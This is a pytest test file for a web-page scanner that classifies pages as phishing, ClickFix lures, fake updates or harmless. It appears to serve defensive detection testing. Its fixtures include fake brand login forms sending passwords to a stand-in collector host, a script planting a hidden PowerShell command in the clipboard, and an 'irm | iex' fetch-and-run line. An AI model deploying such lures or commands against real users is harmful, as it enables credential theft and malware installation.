"""Tests for the verdict: made-up pages go through the page analysis and the rules."""

from __future__ import annotations

import pytest

from socbox.analyzers.page_content import PageContentAnalyzer
from socbox.analyzers.url_lexical import URLLexicalAnalyzer
from socbox.config import load_config
from socbox.detectors import Evidence, malware, phishing
from socbox.models import (
    AnalyzerResult,
    AnalyzerStatus,
    FeedResult,
    FileDownloadInfo,
    Finding,
    RiskCategory,
)
from socbox.scanner import _note_address
from socbox.verdict import Verdict, decide, outside_evidence
from socbox.visit import Request, Screen, Visit

QUIET = [
    AnalyzerResult(name, AnalyzerStatus.COMPLETED)
    for name in ("URL Lexical Analysis", "WHOIS/DNS Inspection", "HTTP Response Analysis")
]
SILENT_FEEDS = [
    FeedResult("VirusTotal", False), FeedResult("Google Safe Browsing", False),
    FeedResult("AbuseIPDB", False),
]
LOGIN = (
    '<title>{brand}</title><p>Sign in to {brand}</p><form action="{to}">'
    '<input name="email"><input type="password" name="p"></form>'
)


def _judge(
    html: str, url: str = "https://site-demo.com/", *, status: int = 200,
    results: list[AnalyzerResult] | None = None, feeds: list[FeedResult] | None = None,
    download: FileDownloadInfo | None = None, captcha: str = "", kind: str = "text/html",
) -> Verdict:
    """Judge *html* as if a browser had shown it at *url*."""
    config = load_config()
    visit = Visit(
        url, [Screen("", url, "", html, status)], captcha=captcha,
        hops=[Request("GET", url, "document", headers={"content-type": kind})],
    )
    facts = [PageContentAnalyzer().read(visit.screens[0], visit, config)]
    _note_address(facts[0], results or QUIET)
    page = PageContentAnalyzer().analyze(visit, facts, config)
    evidence = [
        *outside_evidence(facts, download),
        *phishing.detect(visit, facts, config), *malware.detect(visit, facts, config),
    ]
    return decide(
        [*(results or QUIET), page], feeds or [], evidence, download, facts[0].problem, config,
    )


def test_fake_login_that_sends_the_password_away() -> None:
    html = LOGIN.format(brand="PayPal", to="https://collector-demo.com/p.php")
    verdict = _judge(html, feeds=SILENT_FEEDS)
    assert verdict.category is RiskCategory.MALICIOUS
    assert verdict.reason == (
        "Fake PayPal sign-in page: it asks for a password and sends it to collector-demo.com."
    )


def test_fake_login_on_an_address_with_the_brands_name() -> None:
    html = LOGIN.format(brand="Bank of America", to="/login.php")
    verdict = _judge(html, "https://bankofamerica-help.com/")
    assert verdict.category is RiskCategory.MALICIOUS


def test_fake_login_on_a_new_domain() -> None:
    new = AnalyzerResult(
        "WHOIS/DNS Inspection", AnalyzerStatus.COMPLETED,
        [Finding("Domain registered very recently (3 days ago)", "high", "new_domain")],
    )
    html = LOGIN.format(brand="Netflix", to="/login.php")
    verdict = _judge(html, results=[new])
    assert verdict.category is RiskCategory.MALICIOUS
    assert "3 days ago" in verdict.reason


def test_a_foreign_brand_and_a_password_alone_need_a_person() -> None:
    verdict = _judge(LOGIN.format(brand="Netflix", to="/login.php"))
    assert verdict.category is RiskCategory.UNCERTAIN
    assert verdict.confidence == 0  # a number would only sound sure


def test_a_news_site_that_names_a_brand_is_not_punished() -> None:
    html = "<title>Microsoft raises its prices</title><h1>Microsoft raises its prices</h1>"
    verdict = _judge(html + "<p>The company said so on Monday.</p>", "https://news-demo.com/")
    assert (verdict.category, verdict.score) == (RiskCategory.NOTHING_FOUND, 0)
    assert any("Microsoft" in text for text in verdict.breakdown["noted"])


@pytest.mark.parametrize("brand, url", [
    ("Microsoft", "https://login.microsoftonline.com/"),
    ("GitHub", "https://github.com/login"),
    ("Apple", "https://www.icloud.com/"),
])
def test_the_brands_own_sign_in_pages(brand: str, url: str) -> None:
    verdict = _judge(LOGIN.format(brand=brand, to="/session"), url)
    assert verdict.category is RiskCategory.NOTHING_FOUND


def test_a_login_page_that_offers_other_sign_ins() -> None:
    html = LOGIN.format(brand="Clinic", to="/in") + "<p>or sign in with Google</p>"
    assert _judge(html).category is RiskCategory.NOTHING_FOUND


CLICKFIX = "<h1>Verify you are human</h1><p>Press Windows + R, then Ctrl + V, then Enter.</p>"


@pytest.mark.parametrize("html", [
    CLICKFIX,
    "<p>Word can't open this. Press Windows + R, then Ctrl + V.</p>"
    "<script>navigator.clipboard.writeText('powershell -w hidden -c calc')</script>",
])
def test_clickfix(html: str) -> None:
    verdict = _judge(html, feeds=SILENT_FEEDS)
    assert verdict.category is RiskCategory.MALICIOUS
    assert verdict.reason.startswith("ClickFix")


def test_an_article_about_clickfix_is_not_an_attack() -> None:
    article = CLICKFIX + "<p>Defenders look at the RunMRU key and the clipboard.</p>" * 40
    assert _judge(article).category is RiskCategory.NOTHING_FOUND


def test_a_copy_button_is_not_an_attack() -> None:
    html = (
        "<h1>Install</h1><pre>irm https://get-demo.dev | iex</pre>"
        "<script>copy.onclick = () => navigator.clipboard.writeText(code.innerText)</script>"
    )
    assert _judge(html).category is RiskCategory.NOTHING_FOUND


def test_fake_update_with_a_program() -> None:
    html = '<h1>Your Chrome is out of date</h1><a href="/ChromeUpdate.exe">Update</a>'
    verdict = _judge(html)
    assert verdict.category is RiskCategory.MALICIOUS
    assert "ChromeUpdate.exe" in verdict.reason


@pytest.mark.parametrize("html, status, words", [
    ("<h1>Not found</h1><p>This page does not exist.</p>", 404, "HTTP 404"),
    ("<p>One moment</p><script src='https://challenges.cloudflare.com/x.js'></script>", 200,
     "CAPTCHA"),
    ("<div id=app></div>", 200, "empty"),
])
def test_a_page_that_nobody_saw_is_not_cleared(html, status, words) -> None:
    verdict = _judge(html, status=status)
    assert verdict.category is RiskCategory.COULD_NOT_CHECK
    assert words in verdict.reason
    assert verdict.confidence == 0.0


def test_a_site_that_does_not_answer_is_not_cleared() -> None:
    verdict = decide(QUIET, SILENT_FEEDS, [], None, "No answer.", load_config())
    assert verdict.category is RiskCategory.COULD_NOT_CHECK


def test_a_captcha_or_a_file_in_place_of_the_page() -> None:
    page = "<p>Welcome to this ordinary page.</p>"
    closed = _judge(page, captcha="closed")
    assert closed.category is RiskCategory.COULD_NOT_CHECK
    assert "A person has to look" in closed.reason
    file = _judge(page, kind="application/json")
    assert file.category is RiskCategory.COULD_NOT_CHECK
    assert "application/json" in file.reason


def test_proof_comes_first_and_every_reason_is_kept() -> None:
    hint = Evidence("phishing", False, "A hint.")
    proof = Evidence("clickfix", True, "The proof.")
    verdict = decide(QUIET, [], [hint, proof, hint], None, "", load_config())
    assert verdict.category is RiskCategory.MALICIOUS
    assert verdict.reason == "The proof."
    assert verdict.attack_type == "clickfix"
    assert verdict.reasons == ["The proof.", "A hint."]
    nothing = decide(QUIET, [], [], None, "", load_config())
    assert (nothing.attack_type, nothing.reasons) == ("", [])


def test_nothing_found_is_the_best_a_page_can_get() -> None:
    verdict = _judge("<h1>My garden</h1><p>Water the tomatoes in the morning.</p>")
    assert verdict.category is RiskCategory.NOTHING_FOUND
    assert "not proof" in verdict.reason
    assert verdict.confidence < 100


def test_a_silent_feed_changes_nothing() -> None:
    html = "<h1>Hello</h1><p>Welcome to this ordinary page.</p>"
    without = _judge(html)
    assert _judge(html, feeds=SILENT_FEEDS).score == without.score


def test_one_google_match_decides() -> None:
    feeds = [FeedResult("VirusTotal", False), FeedResult("Google Safe Browsing", True)]
    verdict = _judge("<h1>Hello</h1><p>An ordinary page.</p>", feeds=feeds)
    assert verdict.category is RiskCategory.MALICIOUS
    assert verdict.reason == "Listed by Google Safe Browsing."


@pytest.mark.parametrize("detections, category", [
    (0, RiskCategory.SUSPICIOUS_DOWNLOAD), (12, RiskCategory.MALICIOUS_DOWNLOAD),
])
def test_downloads(detections: int, category: RiskCategory) -> None:
    file = FileDownloadInfo(
        True, filename="tool.exe", vt_detections=detections, vt_total_engines=70,
    )
    verdict = _judge("<p>Your download starts now.</p>", download=file)
    assert verdict.category is category


# Gaps that the first test on live phishing pages showed (December 2026).

ROBLOX = "<title>{name} - Roblox</title><h1>{name}</h1><p>Sign Up, Log In</p>"


@pytest.mark.parametrize("host", ["www.roblox.com.pt", "www.robiox.com.gr"])
def test_a_copy_under_the_brands_name(host: str) -> None:
    verdict = _judge(ROBLOX.format(name="Player"), f"https://{host}/users/1/profile")
    assert verdict.category is RiskCategory.MALICIOUS
    assert "Copy of Roblox" in verdict.reason


@pytest.mark.parametrize("brand, url", [
    ("Roblox", "https://www.roblox.com/users/1/profile"),
    ("Amazon", "https://www.amazon.de/"),
])
def test_the_brand_itself_is_no_copy(brand: str, url: str) -> None:
    html = f"<title>{brand}</title><p>Welcome back, please look around.</p>"
    verdict = _judge(html, url)
    assert verdict.category is RiskCategory.NOTHING_FOUND


def test_a_bank_may_name_apple_and_google() -> None:
    text = "<p>Apple and Google devices. Download on the App Store.</p>" * 4
    html = f'<title>First Bank</title>{text}<form action="/in"><input type="password"></form>'
    verdict = _judge(html, "https://www.firstbank-example.com/")
    assert verdict.category is RiskCategory.NOTHING_FOUND


@pytest.mark.parametrize("label, host, category", [
    ("Passworcl", "mail-example.com", RiskCategory.MALICIOUS),
    ("Password *", "webmail.weebly.com", RiskCategory.MALICIOUS),
    ("Password", "mail-example.com", RiskCategory.UNCERTAIN),
    ("Passport", "webmail.weebly.com", RiskCategory.NOTHING_FOUND),
])
def test_a_password_in_a_text_field(label, host, category) -> None:
    html = (
        "<title>Home</title><p>Please fill in the form below.</p>"
        f'<form><label for="a">{label}</label><input type="text" id="a"></form>'
    )
    assert _judge(html, f"https://{host}/").category is category


def test_cloudflares_warning_is_not_a_download() -> None:
    html = "<title>Suspected Phishing | Cloudflare</title><p>This website has been reported.</p>"
    verdict = _judge(html)
    assert verdict.category is RiskCategory.MALICIOUS
    assert "Cloudflare" in verdict.reason
    # Cloudflare saw the attack, not SOC Box.
    assert verdict.breakdown["clues"][0]["kind"] == "feeds"
    assert verdict.confidence < 95


def test_a_reward_for_an_account_name_needs_a_person() -> None:
    html = (
        "<title>Rapid</title><p>Claim your 100,000 coins. Enter your username to connect. "
        "Verification Required</p>"
    )
    assert _judge(html).category is RiskCategory.UNCERTAIN


@pytest.mark.parametrize("title, host, category", [
    ("MetaMask® Login | Getting Started", "web-demo.typedream.app", RiskCategory.UNCERTAIN),
    ("Official Trézor® Startup Guide", "start-demo.pages.dev", RiskCategory.UNCERTAIN),
    ("How we use GitHub Actions", "team-demo.github.io", RiskCategory.NOTHING_FOUND),
    ("MetaMask® Login | Getting Started", "site-demo.com", RiskCategory.NOTHING_FOUND),
])
def test_a_page_that_presents_itself_as_a_brand(title, host, category) -> None:
    html = f"<title>{title}</title><p>Everything you need to know to get started today.</p>"
    assert _judge(html, f"https://{host}/").category is category


def test_a_brand_on_a_new_domain_needs_a_person() -> None:
    new = AnalyzerResult(
        "WHOIS/DNS Inspection", AnalyzerStatus.COMPLETED,
        [Finding("Domain registered very recently (11 days ago)", "high", "new_domain")],
    )
    html = "<title>PDF Viewer</title><h1>Adobe Acrobat</h1><p>Open this on a computer.</p>"
    verdict = _judge(html, results=[new])
    assert verdict.category is RiskCategory.UNCERTAIN
    assert "11 days ago" in verdict.reason


def test_a_short_sign_in_page_with_a_captcha_script_is_not_a_gate() -> None:
    script = '<script src="https://www.google.com/recaptcha/enterprise.js"></script>'
    page = f'<title>Welcome back</title>{script}<p>Log in to go on.</p>{{}}'
    seen = _judge(page.format('<input type="email">'))
    assert seen.category is RiskCategory.NOTHING_FOUND
    assert _judge(page.format("")).category is RiskCategory.COULD_NOT_CHECK


@pytest.mark.parametrize("domain, close", [
    ("gitlab.com", False), ("githud.com", True), ("g00gle.com", True), ("micros0ftt.com", True),
])
def test_lookalike_names(domain, close) -> None:
    result = URLLexicalAnalyzer().analyze(f"https://{domain}/", load_config())
    assert any("typosquatting" in f.description for f in result.findings) is close
